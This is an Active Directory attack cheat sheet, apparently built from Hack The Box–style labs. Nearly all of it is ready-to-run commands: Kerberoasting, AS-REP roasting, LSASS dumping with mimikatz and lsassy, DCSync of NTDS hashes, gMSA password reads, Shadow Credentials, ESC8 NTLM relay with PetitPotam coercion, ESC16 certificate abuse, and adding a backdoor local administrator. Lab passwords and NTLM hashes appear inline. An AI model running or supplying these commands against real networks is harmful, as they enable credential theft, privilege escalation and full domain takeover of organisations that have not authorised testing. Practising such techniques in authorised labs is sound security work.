
## Getting TGT

```bash
impacket-getTGT checkpoint.htb/alex.turner:'Checkpoint2024!'
export KRB5CCNAME=alex.turner.ccache
klist

# Alternative
kinit alex

# for SMB access
export KRB5CCNAME=/path/to/user.ccache
kvno cifs/DC.example.htb
```


## hosts & krb5

```bash
nxc smb $target --generate-hosts-file /tmp/hosts.tmp && sudo tee -a /etc/hosts < /tmp/hosts.tmp && rm /tmp/hosts.tmp

sudo nxc smb $target --generate-krb5-file /etc/krb5.conf
```

## Pivoting

```bash
# Terminal 1 - Ligolo server
sudo ./proxy -selfcert
# In ligolo console:
ifcreate --name ligolo
route_add --name ligolo --route 192.168.2.0/24
route_add --name ligolo --route 240.0.0.1/32

listener_add --addr 0.0.0.0:8080 --to 127.0.0.1:8000 --tcp
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

## Misc

```bash
sshpass -p 'Pssw0rd' ssh 'user$'@sql01.abc.local

net user bob P@ssw0rd /add && net localgroup Administrators bob /add

impacket-addcomputer 'dc'/'user':'pass' -computer-name 'GATARI' -computer-pass 'P@ssw0rd'

# trust enum
nxc ldap dc -u 'user' -p 'pass' --query "(objectClass=trustedDomain)" "cn flatName trustDirection trustType"

# powershell history path
C:\Users\Name\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# mimikatz
.\mimikatz.exe "sekurlsa::logonpasswords" "exit"
# dumping lsass using nxc
nxc smb srv01.backward.rv -u 'gatari$' -p 'P@ssw0rd' -M lsassy
```

## Machine Account

```bash
# Maq
nxc ldap domain -u 'user' -p 'pass' -M maq

# creating machine account
nxc smb dc -u 'user' -p 'pass' -M add-computer -o NAME="machine1$" PASSWORD='P@ssw0rd'


# Cross domain
nxc ldap dc02 -u 'user' -H 'hash' -d 'domain1' -M maq

nxc smb dc02 -u 'natasha.lim' -H 'hash' -d 'domain1' -M add-computer -o NAME="gatari$" PASSWORD='P@ssw0rd'
```
## DNS Enum

```bash
adidnsdump -u 'domain\user' -p 'pass' dc.abc.local 
```

## Kerberoasting

```bash
nxc ldap <domain> -u 'user' -p 'pass' --query "(&(objectClass=user)(servicePrincipalName=*))" "samAccountName servicePrincipalName"

nxc ldap <domain> -u 'user' -p 'pass' --kerberoasting service_tickets.txt

impacket-GetUserSPNs -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend -request-user sqldev

# swp file recovery
vim -r .file.swp
```

## Targeted-kerberoast

```bash
nxc ldap 192.168.0.104 -u harry -p pass --kerberoasting output.txt --targeted-kerberoast victim1 victim2

nxc ldap 192.168.0.104 -u harry -p pass --kerberoasting output.txt --targeted-kerberoast users.list
```

## AS-REP Roasting
`
```bash
nxc ldap dc -u 'user' -p 'pass' --asreproast 'asrep.out'
```

## BloodyAD

```bash
# enumerate writable obj
bloodyAD --host 'dc.abc.local' -u 'user' -p ':hash' get writable

# change password
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p <PASSWORD> set password <TARGET_USER> '<NEW_PASSWORD>'

# adding account to group
bloodyAD --host 'dc' -u 'user' -p 'pass' add groupMember 'developers' 'machine1$'
# cross domain (generic all)
bloodyAD --host 'dc02.abc' -u 'user' -p ':hash' -d 'domain1' add groupMember 'sysadmins' 'gatari$'

# WriteSPN (Targeted Kerberoast)
# set SPN
bloodyAD --host 'dc' -u 'user' -p 'pass' set object 'target' servicePrincipalName -v 'http/pwned'
# DO Kerberoasting here then unset
# unset SPN
bloodyAD --host 'dc' -u 'user' -p 'pass' set object 'target' servicePrincipalName
```


## Shadow Credential

```bash
certipy-ad shadow auto -username p.agila@fluffy.htb -password 'prometheusx-303' -account ca_svc
```

## Bloodhound

```bash
bloodhound-ce-python -u 'user' -p 'pass' -d 'domain' -c 'All' -ns '10.5.10.10' --zip

# cross forest enum
bloodhound-ce-python -u 'user@domain1' -p 'pass' -d 'domain2' -c 'All' -ns '10.5.10.12' --zip

nxc ldap abc.local -u '' -p '' --bloodhound --collection All --dns-server ip
```

## DCSync

```bash
nxc smb dc -u 'user' -H 'hash' --ntds --user 'Administrator'
```

## ReadGMSAPassword

```bash
nxc ldap 10.10.10.10 -u 'user' -p 'pass' --gmsa
```

## Time Sync

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.100.137
```

# Privilege Escalation

## Shadow Credential

**Shadow Credentials** abuse the `msDS-KeyCredentialLink` attribute to add an attacker-controlled public key for PKINIT authentication.

In BloodHound, `AddKeyCredentialLink` means a user can write to that attribute and potentially take over the target account.

- https://github.com/ShutdownRepo/pywhisker

```bash
# The command below generates an `X.509 certificate` and writes the `public key` to the victim user's `msDS-KeyCredentialLink` attribute
cd ~/tools/AD/pywhisker
source .venv/bin/activate
python pywhisker/pywhisker.py --dc-ip 10.129.234.109 -d INLANEFREIGHT.LOCAL -u wwhite -p 'package5shores_topher1' --target jpinkman --action add -debug

# Request TGT
# https://github.com/dirkjanm/PKINITtools/raw/refs/heads/master/gettgtpkinit.py
# change password from the above cmd
python3 gettgtpkinit.py -cert-pfx ../eFUVVTPf.pfx -pfx-pass 'bmRH4LK7UwPrAOfvIx6W' -dc-ip 10.129.234.109 INLANEFREIGHT.LOCAL/jpinkman /tmp/jpinkman.ccache
```

## ESC8

```bash
impacket-ntlmrelayx -t http://10.0.30.19/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Two options (PetitPotam or printerbug)
# PetitPotam
python3 PetitPotam.py -u jtrueblood -p 'blood_brothers' -d shadow.gate <YOUR_IP> 10.0.30.19

# printerbug - https://github.com/dirkjanm/krbrelayx/raw/refs/heads/master/printerbug.py
python3 printerbug.py INLANEFREIGHT.LOCAL/wwhite:"package5shores_topher1"@10.129.234.109 10.10.16.12
```

```bash
# exploit via SMB
# add the magic DNS entry
# DNS record = [Target DC NetBIOS Name] + [Static Magic Blob]
# Example: dc01 + 1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA
bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord <DC_NetBIOS>1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA <YOUR_IP>

# listener
certipy relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController

nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam

```

```bash
# Two options
# certipy
certipy auth -pfx 'dc.pfx' -dc-ip '10.0.0.100'

# pkinit
[ -d PKINITtools ] || git clone https://github.com/dirkjanm/PKINITtools.git; \
cd PKINITtools && \
uv venv .venv && \
source .venv/bin/activate && \
uv pip install -r requirements.txt && \
uv pip install -I git+https://github.com/wbond/oscrypto.git && \
uv run python gettgtpkinit.py -cert-pfx ../krbrelayx/DC01\$.pfx -dc-ip 10.129.234.109 'inlanefreight.local/dc01$' /tmp/dc.ccache
```

## ESC16

```bash
# update UPN
certipy-ad account update -username "p.agila@fluffy.htb" -p "prometheusx-303" -user ca_svc -upn 'administrator'

# request cert
certipy-ad req -u 'ca_svc' -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip '10.10.11.69' -target 'dc01.fluffy.htb' -ca 'fluffy-DC01-CA' -template 'User'

# fixed the previous change
certipy-ad account update -username "p.agila@fluffy.htb" -p "prometheusx-303" -user ca_svc -upn 'ca_svc@fluffy.htb'

certipy-ad auth -pfx administrator.pfx -domain 'fluffy.htb' -dc-ip 10.10.11.69
```